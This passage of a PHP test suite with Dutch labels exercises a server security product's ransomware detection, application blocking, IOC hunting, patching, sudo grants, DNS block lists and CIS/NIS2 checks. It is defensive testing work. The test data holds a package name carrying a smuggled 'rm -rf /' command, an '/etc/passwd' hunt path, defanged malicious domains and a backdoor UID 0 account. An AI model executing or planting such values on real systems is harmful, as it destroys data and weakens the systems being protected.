$j = Eol::judge($det['debian'], $deb, $now);
ok($j['state'] === 'eol' && $j['successor'] === '13' && Eol::level($det['debian'], $j['state']) === 'crit', 'end-of-life: Debian 11 buiten ondersteuning = critical, opvolger 13');
$j = Eol::judge(['cycle' => '12', 'kind' => 'os', 'vendor' => true], [['cycle' => '12', 'eol' => '2027-01-15']], $now);
ok($j['state'] === 'soon' && $j['days'] === 66 && Eol::level(['kind' => 'os', 'vendor' => true], 'soon') === 'warn', 'end-of-life: binnen 90 dagen = warning, met het aantal dagen');
ok(Eol::level($det['php'], 'eol') === 'info' && Eol::level($det['docker-engine'], 'eol') === 'warn', 'end-of-life: software uit de distributie = ter info, van de leverancier (docker-ce) = warning');
ok(Eol::judge(['cycle' => '8', 'kind' => 'os', 'vendor' => true], [['cycle' => '8.2', 'eol' => false]], $now)['known'], 'end-of-life: cyclus op de major gevonden (Proxmox 8 → 8.2)');

section('Ransomware (1.228.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('ci-nas', '10.0.0.95', 'agent', '1.90.0')");
$hr = (int) db()->lastInsertId();
ok(Ransom::agentLines($hr) === [], 'ransomware: zonder mappen geen regels voor de agent');
$err = '';
try { Ransom::save($hr, ['paths' => ['/proc/self']], 'ci'); } catch (InvalidArgumentException $e) { $err = $e->getMessage(); }
ok($err !== '', 'ransomware: /proc als map geweigerd');
$info = Ransom::save($hr, ['paths' => ['/mnt/tank/data/', '/mnt/tank/data'], 'snap' => 1, 'canary' => 1, 'kill' => 0], 'ci');
$lines = Ransom::agentLines($hr);
ok(count($info['paths']) === 1 && $info['paths'][0]['p'] === '/mnt/tank/data' && count($lines) === 2 && str_starts_with($lines[0], "0\transom\t1\t0\t1")
    && str_contains($lines[1], base64_encode('/mnt/tank/data')) && str_ends_with($lines[1], "\t300"), 'ransomware: map opgeslagen (dubbel en slash weg) en naar de agent met de ondergrens als drempel');
ok((int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'ransom'", [$hr])->fetchColumn() === 1, 'ransomware: instellen staat in het logboek van de server');
$k = Ransom::key('/mnt/tank/data');
$st = db()->prepare('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = VALUES(updated_at)');
$hostRow = q('SELECT * FROM hosts WHERE id = ?', [$hr])->fetch();
Ransom::fromAgent($hostRow, ['ransom' => ['on' => 1, 'cand' => [['smb', '/mnt/tank/data']], 'paths' => [['k' => $k, 'p' => '/mnt/tank/data', 'n' => 12, 'ext' => 0, 'notes' => 0, 'enc' => 0, 'canary' => 'ok', 'chit' => '', 'hit' => 0]]]], $st, now());
ok(!q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ?", [$hr])->fetchColumn(), 'ransomware: rustige ronde = geen incident');
Ransom::fromAgent($hostRow, ['ransom' => ['on' => 1, 'paths' => [['k' => $k, 'p' => '/mnt/tank/data', 'n' => 900, 'ext' => 0, 'notes' => 0, 'enc' => 0, 'canary' => 'ok', 'chit' => '', 'hit' => 0]]]], $st, now());
ok((int) q("SELECT severity FROM ids_incidents WHERE host_id = ? AND type = 'ransom_mass'", [$hr])->fetchColumn() === 1, 'ransomware: heel veel tegelijk zonder kenmerken = warning (back-up?)');
Ransom::fromAgent($hostRow, ['ransom' => ['on' => 1, 'paths' => [['k' => $k, 'p' => '/mnt/tank/data', 'n' => 40, 'ext' => 12, 'notes' => 1, 'enc' => 5, 'canary' => 'alarm',
    'chit' => '!0-RzSense-lokaas-niet-aanraken.txt is gewijzigd; ', 'hit' => 1, 'snap' => 'tank/data@rzsense-ransom-1', 'ex' => ['a.doc.lockbit'], 'killed' => [['pid' => 4321, 'comm' => 'smbd', 'ip' => '192.168.1.66']]]]]], $st, now());
$inc = q("SELECT severity, detail, ip FROM ids_incidents WHERE host_id = ? AND type = 'ransom'", [$hr])->fetch();
ok($inc && (int) $inc['severity'] === 2 && str_contains($inc['detail'], 'tank/data@rzsense-ransom-1') && str_contains($inc['detail'], 'lokaas') && $inc['ip'] === '192.168.1.66',
    'ransomware: sterk signaal = critical incident, met de snapshot, het lokaas en het IP van de pc');
$b = ['hist' => array_merge(array_fill(0, 150, 10), array_fill(0, 18, 200))];
ok(Ransom::threshold(['hist' => [5, 6]]) === 300 && Ransom::threshold($b) === 800, 'ransomware: drempel = ondergrens tot 3 dagen geleerd, daarna 4 × het 95e percentiel');
q('DELETE FROM hosts WHERE id = ?', [$hr]);

section("Programma's en jagen (1.229.0)");
q("INSERT INTO hosts (name, address, mode, agent_version, appctl_since) VALUES ('ci-apps', '10.0.0.96', 'agent', '1.91.0', NOW() - INTERVAL 30 DAY)");
$ha = (int) db()->lastInsertId();
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('ci-apps-nieuw', '10.0.0.97', 'agent', '1.91.0')");
$hl = (int) db()->lastInsertId();
ok(AppControl::agentLines($ha) === ["0\tapps\t0"], "programma's: aan voor de agent, zonder stoppen en zonder blokkades");
$shaA = str_repeat('a', 64); $shaB = str_repeat('b', 64); $shaP = str_repeat('c', 64);
$st = db()->prepare('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = VALUES(updated_at)');
$rowA = q('SELECT * FROM hosts WHERE id = ?', [$ha])->fetch();
$rep = ['apps' => ['on' => 1, 'n' => 3, 'new' => [['p' => '/usr/bin/bash', 'sha' => $shaP, 'pkg' => 'bash', 'u' => 'root', 'cmd' => 'bash'],
    ['p' => '/opt/x/tool', 'sha' => $shaA, 'pkg' => '', 'u' => 'www', 'cmd' => '/opt/x/tool --password=geheim123 run']], 'run' => [$shaA]]];
AppControl::fromAgent($rowA, $rep, $st, now());
AppControl::fromAgent($rowA, $rep, $st, now());
$sa = q('SELECT status, cmd FROM app_seen WHERE host_id = ? AND sha = ?', [$ha, $shaA])->fetch();
ok($sa && $sa['status'] === 'new' && (string) q('SELECT status FROM app_seen WHERE host_id = ? AND sha = ?', [$ha, $shaP])->fetchColumn() === 'pkg'
    && (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'app_new'", [$ha])->fetchColumn() === 1
    && (int) q("SELECT severity FROM ids_incidents WHERE host_id = ? AND type = 'app_new'", [$ha])->fetchColumn() === 1,
    "programma's: uit een pakket = goed, zonder pakket na de leerperiode = één warning (niet dubbel)");
ok(!str_contains((string) $sa['cmd'], 'geheim123'), "programma's: wachtwoord in de opdrachtregel gemaskeerd");
AppControl::fromAgent(q('SELECT * FROM hosts WHERE id = ?', [$hl])->fetch(), ['apps' => ['on' => 1, 'new' => [['p' => '/opt/x/tool', 'sha' => $shaA, 'pkg' => '']]]], $st, now());
ok((string) q('SELECT status FROM app_seen WHERE host_id = ? AND sha = ?', [$hl, $shaA])->fetchColumn() === 'learn'
    && !q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'app_new'", [$hl])->fetchColumn(), "programma's: in de leerperiode geleerd, geen incident");
AppControl::decide('allow', $shaA, '', $ha, 'eigen tool', 'ci');
ok((string) q('SELECT status FROM app_seen WHERE host_id = ? AND sha = ?', [$ha, $shaA])->fetchColumn() === 'ok'
    && (string) q("SELECT status FROM ids_incidents WHERE host_id = ? AND type = 'app_new'", [$ha])->fetchColumn() === 'done'
    && (string) q('SELECT status FROM app_seen WHERE host_id = ? AND sha = ?', [$hl, $shaA])->fetchColumn() === 'learn',
    "programma's: toestaan op één server sluit het incident, de andere server blijft zoals hij was");
$err = '';
try { AppControl::decide('block', '', '/usr/', 0, '', 'ci'); } catch (InvalidArgumentException $e) { $err = $e->getMessage(); }
ok($err !== '', "programma's: een brede map (/usr/) blokkeren kan niet");
AppControl::decide('block', '', '/opt/evil/', 0, 'test', 'ci');
AppControl::fromAgent($rowA, ['apps' => ['on' => 1, 'new' => [['p' => '/opt/evil/miner', 'sha' => $shaB, 'pkg' => '']]]], $st, now());
ok((string) q('SELECT status FROM app_seen WHERE host_id = ? AND sha = ?', [$ha, $shaB])->fetchColumn() === 'block' && in_array("0\tappblock\t$shaB", AppControl::agentLines($ha), true),
    "programma's: blokkeren op map: nieuw programma daarin = geblokkeerd, en de vingerafdruk gaat naar de agent");
AppControl::fromAgent($rowA, ['apps' => ['on' => 1, 'blk' => [['p' => '/opt/evil/miner', 'sha' => $shaB, 'u' => 'root', 'killed' => 1]]]], $st, now());
ok((int) q("SELECT severity FROM ids_incidents WHERE host_id = ? AND type = 'app_block'", [$ha])->fetchColumn() === 2, "programma's: geblokkeerd en het draaide = critical");
ok((int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'appctl'", [$ha])->fetchColumn() >= 3, "programma's: gezien, toegestaan en geblokkeerd staan in het logboek");
$pz = Ioc::parse("1.2.3[.]4, hxxp://Evil-Domain[.]com/pad?x=1 $shaB /tmp/.x/kworker d41d8cd98f00b204e9800998ecf8427e zomaar");
ok(array_column($pz['iocs'], 'kind') === ['ip', 'domain', 'sha', 'path'] && $pz['iocs'][1]['value'] === 'evil-domain.com' && count($pz['skipped']) === 2,
    'jagen: IP, URL → domein, sha256 en pad herkend (ook onschadelijk gemaakt), md5 en losse woorden overgeslagen');
q("INSERT INTO ssh_events (host_id, at, ok, ip, username) VALUES (?, NOW(), 0, '203.0.113.77', 'root')", [$ha]);
$sr = Ioc::search([['kind' => 'ip', 'value' => '203.0.113.77'], ['kind' => 'sha', 'value' => $shaB], ['kind' => 'ip', 'value' => '198.51.100.1']], 7);
ok($sr['hits'] >= 2 && $sr['iocs'][2]['n'] === 0 && in_array('ssh', array_column($sr['iocs'][0]['hits'] ?: $sr['iocs'][1]['hits'], 'src'), true) || in_array('ssh', array_column(array_merge(...array_column($sr['iocs'], 'hits')), 'src'), true),
    'jagen: IP gevonden in SSH-pogingen, vingerafdruk bij de programma\'s, onbekend IP niet');
$hu = Ioc::hunt("$shaB\n/etc/passwd", 7, true, 'ci');
$lines = Ioc::agentLines($ha);
ok($hu['agents']['asked'] >= 1 && $lines[0] === "0\tiochunt\t" . $hu['id'] && in_array("0\tiocsha\t$shaB", $lines, true) && in_array("0\tiocpath\t" . base64_encode('/etc/passwd'), $lines, true),
    'jagen: de agents krijgen de opdracht (vingerafdrukken en paden)');
Ioc::fromAgent($rowA, ['ioc' => ['id' => $hu['id'], 'files' => 1200, 'secs' => 4, 'hits' => [['t' => 'path', 'v' => '/etc/passwd', 'p' => '/etc/passwd']]]]);
$g = Ioc::get($hu['id']);
ok(!q('SELECT ioc_req FROM hosts WHERE id = ?', [$ha])->fetchColumn() && isset($g['agents']['done'][$ha]) && (int) q("SELECT severity FROM ids_incidents WHERE host_id = ? AND type = 'ioc'", [$ha])->fetchColumn() === 2,
    'jagen: uitkomst van de agent bij de jacht, opdracht weg, treffer = critical');
Ioc::watchAdd('203.0.113.88', 'ci', 'ci');
save_setting('ioc_state', '');
q("INSERT INTO ssh_events (host_id, at, ok, ip, username) VALUES (?, NOW(), 1, '203.0.113.88', 'admin')", [$ha]);
Ioc::cron();
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'ioc' AND ip = '203.0.113.88'", [$ha])->fetchColumn() === 1
    && (int) q("SELECT hits FROM ioc_watch WHERE value = '203.0.113.88'")->fetchColumn() >= 1, 'jagen: bewaakt spoor gezien = incident en teller');
q('DELETE FROM hosts WHERE id IN (?, ?)', [$ha, $hl]);
q('DELETE FROM app_rules'); q('DELETE FROM ioc_watch');

section('Updates installeren (1.230.0)');
q("INSERT INTO hosts (name, address, mode, agent_version, commands) VALUES ('ci-patch', '10.0.0.98', 'agent', '1.92.0', 'root')");
$hp = (int) db()->lastInsertId();
q("INSERT INTO hosts (name, address, mode, agent_version, agent_update_via) VALUES ('ci-ha', '10.0.0.99', 'agent', '1.92.0', 'ha')");
$hh = (int) db()->lastInsertId();
$st = db()->prepare('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = VALUES(updated_at)');
$rowP = q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch();
ok(Patch::agentLines($hp) === ["0\tpatch\t1"] && Patch::kind($rowP) === 'linux', 'updates: aan voor de agent (Linux)');
Patch::fromAgent($rowP, ['patch' => ['mgr' => 'dpkg', 'avail' => 2, 'sec' => 1, 'rb' => 1, 'list' => [['libssl3', '3.0.13-4', 1], ['vim', '9.1.1', 0], ['; rm -rf /', '1', 1]]]], $st, now());
// 1.281.3: het rapport komt eens per uur mee; het opruimen na een gewoon rapport mag het niet weggooien
q("UPDATE agent_data SET updated_at = NOW() - INTERVAL 1 MINUTE WHERE host_id = ? AND metric = 'patch'", [$hp]);
Paths::cleanAgentData($hp, now());
$inf = Patch::info(q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch());
ok($inf['at'] !== null, 'updates: het rapport blijft na het opruimen van een volgend agentrapport');
ok($inf['avail'] === 2 && $inf['sec'] === 1 && $inf['rb'] && count($inf['list']) === 2 && $inf['mode'] === 'manual' && $inf['scope'] === 'security' && !isset($inf['snap']),
    'updates: klaarstaande updates opgeslagen (rare pakketnaam eruit), standaard met de hand, alleen beveiliging, geen snapshot (1.238.1)');
ok(Patch::request($rowP, 'security', 'ci') === true, 'updates: beveiligingsupdates gevraagd');
$req = json_decode((string) q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$hp])->fetchColumn(), true);
$resp = Vulns::agentReport(q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch(), []);
ok($req['mode'] === 'security' && $req['pkgs'] === ['libssl3'] && ($resp['pkg_upgrade']['mode'] ?? '') === 'security' && !isset($resp['pkg_upgrade']['snap']) && $resp['pkg_upgrade']['pkgs'] === [],
    'updates: de agent krijgt mode security zonder snapshot en zonder namen (hij kiest zelf wat er klaarstaat)');
ok(is_string(Patch::request(q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch(), 'all', 'ci')), 'updates: niet twee tegelijk');
Vulns::agentReport(q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch(), ['pkg_result' => ['id' => $req['id'], 'ok' => true, 'log_b64' => base64_encode("Snapshot gemaakt: rpool/ROOT/debian@rzsense-patch-1\nSetting up libssl3 ...\n")]]);
$acts = q("SELECT action FROM host_actions WHERE host_id = ? AND module = 'patch' ORDER BY id", [$hp])->fetchAll(PDO::FETCH_COLUMN);
ok(!q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$hp])->fetchColumn() && !in_array('Snapshot gemaakt voor de updates', $acts, true) && in_array('Beveiligingsupdates geïnstalleerd', $acts, true),
    'updates: uitkomst in het logboek, opdracht klaar');
Patch::save($hp, ['mode' => 'auto', 'time' => '03:30', 'scope' => 'all', 'snap' => 1], 'ci');
$rowP = q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch();
$day = strtotime('tomorrow');
ok(Patch::due(['patch_last' => null] + $rowP, $day + 3 * 3600 + 45 * 60) && !Patch::due(['patch_last' => null] + $rowP, $day + 7 * 3600)
    && !Patch::due(['patch_last' => date('Y-m-d H:i:s', $day + 3 * 3600 + 40 * 60)] + $rowP, $day + 3 * 3600 + 50 * 60),
    'updates: elke dag om 03:30 (tot 3 uur later), en maar één keer');
q("INSERT INTO maint_windows (scope, ref_id, dow, start, minutes, reason, created_at) VALUES ('host', ?, 0, ?, 120, 'ci', NOW())", [$hp, date('H:i', time() - 600)]);
Advice::windowSave(['scope' => 'host', 'ref_id' => $hp, 'dow' => 0, 'start' => '00:00', 'minutes' => 1, 'reason' => 'leeg']);   // cache van de vensters verversen
Patch::save($hp, ['mode' => 'window', 'scope' => 'security', 'snap' => 1], 'ci');
ok(Patch::due(['patch_last' => null] + q('SELECT * FROM hosts WHERE id = ?', [$hp])->fetch()) || date('H') === '00', 'updates: in het vaste onderhoudsvenster van de server');
q("INSERT INTO hosts (name, address, mode, agent_version, commands) VALUES ('ci-self', '127.0.0.1', 'agent', '1.92.0', 'root')");
$hs = (int) db()->lastInsertId();
$err = '';
try { Patch::save($hs, ['mode' => 'auto'], 'ci'); } catch (InvalidArgumentException $e) { $err = $e->getMessage(); }
ok($err !== '' && Patch::isSelf(q('SELECT * FROM hosts WHERE id = ?', [$hs])->fetch()), 'updates: de RzSense-server zelf alleen met de hand');
$rowH = q('SELECT * FROM hosts WHERE id = ?', [$hh])->fetch();
Patch::fromAgent($rowH, ['patch' => ['mgr' => 'ha', 'avail' => 3, 'list' => [['core', '2026.11.2', 0, 'Home Assistant Core'], ['os', '16.3', 0], ['addon:core_mosquitto', '6.5', 0, 'Mosquitto']]]], $st, now());
ok(Patch::request($rowH, null, 'ci') === true, 'updates: Home Assistant gevraagd');
$r1 = Patch::agentResponse($rowH);
$r2 = Patch::agentResponse($rowH);
ok(($r1['ha_update']['what'] ?? null) === ['core', 'addon:core_mosquitto'] && $r2 === [], 'updates: Home Assistant Core en add-ons, het OS niet, en maar één keer meegestuurd');
Patch::fromAgent($rowH, ['ha_upd_result' => ['id' => $r1['ha_update']['id'], 'ok' => 'core addon:core_mosquitto', 'bad' => '']], $st, now());
ok(!q('SELECT patch_ha_req FROM hosts WHERE id = ?', [$hh])->fetchColumn() && (int) q("SELECT ok FROM host_actions WHERE host_id = ? AND module = 'patch' ORDER BY id DESC LIMIT 1", [$hh])->fetchColumn() === 1,
    'updates: uitkomst van Home Assistant in het logboek');
q('DELETE FROM hosts WHERE id IN (?, ?, ?)', [$hp, $hh, $hs]);
q("DELETE FROM maint_windows WHERE reason IN ('ci', 'leeg')");

section('Tijdelijk sudo, AdGuard-lijst en nieuwe domeinen (1.231.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('ci-sudo', '10.0.0.101', 'agent', '1.93.0')");
$hsd = (int) db()->lastInsertId();
$rowS = q('SELECT * FROM hosts WHERE id = ?', [$hsd])->fetch();
$err = '';
try { Sudo::grant($rowS, 'root', 30, 'test', 'ci'); } catch (InvalidArgumentException $e) { $err = $e->getMessage(); }
$err2 = '';
try { Sudo::grant($rowS, 'alice', 30, '', 'ci'); } catch (InvalidArgumentException $e) { $err2 = $e->getMessage(); }
ok($err !== '' && $err2 !== '', 'sudo: root kan niet, en een reden is verplicht');
$gid = Sudo::grant($rowS, 'Alice', 9999, 'storing nginx', 'ci');
$lines = Sudo::agentLines($hsd);
$mins = (int) q('SELECT TIMESTAMPDIFF(MINUTE, NOW(), until) FROM sudo_grants WHERE id = ?', [$gid])->fetchColumn();
ok(count($lines) === 1 && str_starts_with($lines[0], "0\tsudo\t$gid\talice\t") && $mins >= 238 && $mins <= 240, 'sudo: naar de agent, kleine letters, hooguit 4 uur');
Sudo::fromAgent($rowS, ['sudo' => [['id' => $gid, 'st' => 'active']]]);
ok((string) q('SELECT state FROM sudo_grants WHERE id = ?', [$gid])->fetchColumn() === 'active', 'sudo: de agent meldt actief');
Sudo::revoke($gid, 'ci');
Sudo::fromAgent($rowS, ['sudo' => [['id' => $gid, 'st' => 'removed']]]);
ok(Sudo::agentLines($hsd) === [] && (string) q('SELECT state FROM sudo_grants WHERE id = ?', [$gid])->fetchColumn() === 'revoked'
    && (int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'sudo'", [$hsd])->fetchColumn() === 2, 'sudo: ingetrokken = niet meer naar de agent, en gevraagd/ingetrokken in het logboek');
q("INSERT INTO sudo_grants (host_id, username, until, reason, by_user, created_at, state) VALUES (?, 'bob', NOW() - INTERVAL 1 MINUTE, 'x', 'ci', NOW() - INTERVAL 31 MINUTE, 'active')", [$hsd]);
Sudo::cron();
ok((string) q("SELECT state FROM sudo_grants WHERE host_id = ? AND username = 'bob'", [$hsd])->fetchColumn() === 'expired', 'sudo: verlopen wordt afgesloten');
save_setting('dnsbl_on', '1');
save_setting('dnsbl_own', "eigen-slecht.example\nniet geldig");
save_setting('dnsbl_allow', 'goed.example');
q("INSERT IGNORE INTO ti_list (kind, value, src, info) VALUES ('d', 'malware-ci.example', 'urlhaus', ''), ('d', 'goed.example', 'threatfox', '')");
Ioc::watchAdd('bewaakt-ci.example', 'ci', 'ci');
$txt = DnsList::render();
ok(str_contains($txt, '||malware-ci.example^') && str_contains($txt, '||bewaakt-ci.example^') && str_contains($txt, '||eigen-slecht.example^')
    && !str_contains($txt, 'goed.example^') && !str_contains($txt, 'niet geldig') && preg_match('/^[0-9a-f]{40}$/', DnsList::token()) === 1,
    'AdGuard-lijst: malware, bewaakt en eigen domeinen, nooit-blokkeren eruit, geheim token');
save_setting('ids_enabled', '1');
save_setting('dns_on', '1');
save_setting('adguard_urls', 'http://127.0.0.1:9');
save_setting('dns_nrd', '1');
$ent = static fn(string $c, string $d) => ['client' => $c, 'client_info' => ['name' => 'laptop'], 'question' => ['name' => $d, 'type' => 'A'], 'reason' => 'NotFilteredNotFound', 'status' => 'NOERROR', 'time' => date('c')];
DnsWatch::check([$ent('192.168.1.91', 'www.gloednieuw-ci.nl'), $ent('192.168.1.91', 'cdn.oud-ci.nl'), $ent('192.168.1.92', 'mail.gloednieuw-ci.nl')]);
$nrdN = DnsWatch::nrdCron(static fn(string $d) => ['created' => $d === 'gloednieuw-ci.nl' ? time() - 3 * 86400 : time() - 800 * 86400]);
ok($nrdN === 1 && (int) q("SELECT COUNT(*) FROM dns_seen WHERE domain IN ('gloednieuw-ci.nl', 'oud-ci.nl') AND checked_at IS NOT NULL")->fetchColumn() === 2
    && (int) q("SELECT severity FROM ids_incidents WHERE type = 'dns_nrd' AND dkey = '192.168.1.91|gloednieuw-ci.nl'")->fetchColumn() === 1,
    'nieuwe domeinen: hoofddomein één keer opgezocht, jonger dan 30 dagen = warning, oud niet');
ok(DnsWatch::nrdCron(static fn(string $d) => throw new RuntimeException('mag niet')) === 0, 'nieuwe domeinen: niet twee keer opgezocht');
save_setting('dns_nrd', '0');
save_setting('dnsbl_on', '0');
q('DELETE FROM hosts WHERE id = ?', [$hsd]);

section('CIS-hardening en NIS2 (1.232.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('ci-cis', '10.0.0.102', 'agent', '1.94.0')");
$hcis = (int) db()->lastInsertId();
$rowC = q('SELECT * FROM hosts WHERE id = ?', [$hcis])->fetch();
Hardening::store($rowC, ['ssh_maxauth' => '6', 'ssh_x11' => 'no', 'ssh_idle' => '300', 'ssh_grace' => '120', 'shadow_perm' => '640 root', 'passwd_perm' => '666 root',
    'crontab_perm' => '600 root', 'pass_max_days' => '99999', 'umask' => '027', 'uid0' => 'toor', 'sys_randomize_va_space' => '2', 'sys_rp_filter' => '0',
    'auditd' => 'yes', 'time_sync' => 'chronyd', 'ww_files' => '', 'legacy_svc' => '23', 'faillock' => 'no', 'pw_minlen' => '14', 'grub_perm' => '644', 'shm_noexec' => 'yes'], static fn() => null);
$items = array_column(Hardening::detail($hcis)['items'], null, 'item');
$want = ['ssh_maxauth' => false, 'ssh_x11' => true, 'ssh_idle' => true, 'ssh_grace' => false, 'shadow_perm' => true, 'passwd_perm' => false, 'crontab_perm' => true,
    'pass_max_days' => false, 'umask' => true, 'uid0' => false, 'sys_randomize_va_space' => true, 'sys_rp_filter' => false, 'auditd' => true, 'time_sync' => true,
    'ww_files' => true, 'legacy_svc' => false, 'faillock' => false, 'pw_minlen' => true, 'grub_perm' => false, 'shm_noexec' => true];
$bad = array_filter($want, static fn($ok, $k) => ($items[$k]['ok'] ?? 'x') !== $ok, ARRAY_FILTER_USE_BOTH);
ok(!$bad && $items['uid0']['cis'] === 5 && $items['shm_noexec']['cis'] === 1 && $items['ssh_x11']['help']['check'] !== '', 'CIS: 20 punten goed beoordeeld, met hoofdstuk en controlecommando' . ($bad ? ' (fout: ' . implode(', ', array_keys($bad)) . ')' : ''));
Hardening::store($rowC, ['uid0' => '', 'ssh_maxauth' => '3'], static fn() => null);
$inc = [];
Hardening::store($rowC, ['uid0' => 'achterdeur', 'ssh_maxauth' => '3'], static function ($sev, $type, $item) use (&$inc) { $inc[] = [$sev, $item]; });
ok($inc === [[2, 'uid0']], 'CIS: een tweede account met UID 0 erbij = critical incident (alleen bij verslechteren)');
$ov = Nis2::overview();
ok(count($ov['measures']) === 10 && !array_diff(array_column($ov['measures'], 'status'), ['ok', 'partial', 'missing', 'manual']) && $ov['measures'][0]['code'] === 'a',
    'NIS2: tien maatregelen (a–j) met een status');
Nis2::saveNote('g', 'Jaarlijkse phishing-training, maart 2026 (alle medewerkers)', true, 'ci');
ok(array_column(Nis2::overview()['measures'], 'status', 'code')['g'] === 'manual' && (int) q("SELECT COUNT(*) FROM host_actions WHERE module = 'nis2'")->fetchColumn() >= 1,
    'NIS2: notitie en zelf als geregeld gemarkeerd, in het logboek');
q("INSERT INTO incidents (source, ref_key, host_id, severity, title, opened_at, updated_at) VALUES ('ids', 'ci-nis2-1', ?, 2, 'Ransomware op ci-cis', NOW() - INTERVAL 20 HOUR, NOW())", [$hcis]);
$iid = (int) db()->lastInsertId();
Nis2::mark($iid, true, 'ci');
$ni = Nis2::incidents()[0] ?? null;
ok($ni && $ni['id'] === $iid && abs(strtotime($ni['warn_due']) - (time() + 4 * 3600)) < 120 && abs(strtotime($ni['notify_due']) - (time() + 52 * 3600)) < 120,
    'NIS2: significant incident: 24 uur en 72 uur vanaf het moment dat het bekend was');
$c1 = Nis2::cron();
$c2 = Nis2::cron();
ok(str_contains((string) $c1, '1 termijn') && $c2 === null, 'NIS2: melding als de 24 uur binnen 6 uur verloopt, maar één keer');
Nis2::sent($iid, 'warn', true, 'ci');
ok((bool) Nis2::incidents()[0]['warn'] && str_contains(Nis2::html(), 'geen juridisch advies') && str_contains(Nis2::html(), 'Ransomware op ci-cis'), 'NIS2: verstuurd aangevinkt, rapport met disclaimer en het incident');
q('DELETE FROM incidents WHERE id = ?', [$iid]);
q('DELETE FROM hosts WHERE id = ?', [$hcis]);
save_setting('nis2_notes', '');
// 1.234.2: één definitie voor geheime en zelf bijgehouden instellingen, één e-mailcontrole
ok(SettingsMeta::skipTransfer('rz_own_ips') && SettingsMeta::skipTransfer('smtp_pass') && SettingsMeta::isSecret('ai_claude_key') && !SettingsMeta::skipTransfer('mail_to')
    && SettingsMeta::isBookkeeping('reports_last') && !SettingsMeta::isBookkeeping('ids_on') && SettingsMeta::skipTransfer('base_url') && !SettingsMeta::isBookkeeping('base_url'),
    'Instellingen: eigen IP-adressen van RzSense gaan niet mee bij export; geheim en bijgehouden op één plek');
$el = email_list('A@Voorbeeld.nl; b@voorbeeld.nl a@voorbeeld.nl,geen-adres');
ok($el['ok'] === ['a@voorbeeld.nl', 'b@voorbeeld.nl'] && $el['bad'] === ['geen-adres'] && !valid_email(str_repeat('a', 190) . '@x.nl'), 'E-mailadressen: één controle (kleine letters, dubbele eruit, ongeldige apart, max. 190)');
ok(Analytics::reportOn() === (Reports::cfg()['month']['on'] || (Reports::cfg()['all']['on'] && in_array('month', Reports::cfg()['all']['parts'], true))) && !method_exists('Ids', 'sendWeekly') && !method_exists('Analytics', 'sendMonthly'), 'Oude rapportfuncties weg; maandrapport aan of uit volgt Rapporten');
// 1.239.0: slimme velden: gekoppelde lijsten, controle, bronnen
$tnOld = (string) setting('trusted_networks', '');
save_setting('trusted_networks', '192.168.50.0/24');
ok(expand_list_tokens(['@lan', '10.0.0.5']) === ['192.168.50.0/24', '10.0.0.5'] && ip_in_list('192.168.50.7', expand_list_tokens(['@lan'])), 'Slimme velden: @lan volgt de lokale netwerken');
ok(valid_ip_or_net('10.0.0.0/8') && valid_ip_or_net('fe80::1') && !valid_ip_or_net('999.1.1.1') && !valid_ip_or_net('10.0.0.0/33') && valid_domain('voorbeeld.nl') && !valid_domain('http://x'),
    'Slimme velden: adressen en domeinen gecontroleerd');
$ps = Pick::sources();
ok($ps['lan'] === ['192.168.50.0/24'] && isset($ps['users'], $ps['emails'], $ps['domains'], $ps['devices'], $ps['hosts'], $ps['wl_ips']), 'Slimme velden: bronnen (netwerken, gebruikers, e-mail, domeinen, apparaten)');
save_setting('trusted_networks', $tnOld);
// 1.238.0: updates voor meerdere servers tegelijk, gespreid
$pb = [];
foreach (['ci-pb-b' => '10.9.9.2', 'ci-pb-a' => '10.9.9.1', 'ci-pb-ha' => '10.9.9.3', 'ci-pb-self' => '127.0.0.1'] as $nm => $ad) {
    q("INSERT INTO hosts (name, address, mode, enabled, agent_update_via) VALUES (?, ?, 'agent', 1, ?)", [$nm, $ad, $nm === 'ci-pb-ha' ? 'ha' : null]);
    $pb[$nm] = (int) db()->lastInsertId();
}
$plan = Patch::plan(array_values($pb), ['mode' => 'auto', 'time' => '23:30', 'step' => 20]);
$byName = array_column($plan, null, 'name');
ok(array_column($plan, 'name') === ['ci-pb-a', 'ci-pb-b', 'ci-pb-self', 'ci-pb-ha'] && $byName['ci-pb-a']['time'] === '23:30' && $byName['ci-pb-b']['time'] === '23:50'
    && !$byName['ci-pb-self']['ok'] && $byName['ci-pb-ha']['time'] === '00:10',
    'Updates in één keer: gespreid (over middernacht), Home Assistant als laatste, RzSense zelf blijft met de hand');
Patch::saveBulk([$pb['ci-pb-a'], $pb['ci-pb-self']], ['mode' => 'auto', 'time' => '02:00', 'step' => 30, 'scope' => 'security'], 'ci');
ok(q('SELECT patch_mode FROM hosts WHERE id = ?', [$pb['ci-pb-a']])->fetchColumn() === 'auto' && q('SELECT patch_time FROM hosts WHERE id = ?', [$pb['ci-pb-a']])->fetchColumn() === '02:00'
    && q('SELECT patch_mode FROM hosts WHERE id = ?', [$pb['ci-pb-self']])->fetchColumn() !== 'auto', 'Updates in één keer: opgeslagen per server, de RzSense-server overgeslagen');
q('DELETE FROM hosts WHERE id IN (' . implode(',', $pb) . ')');
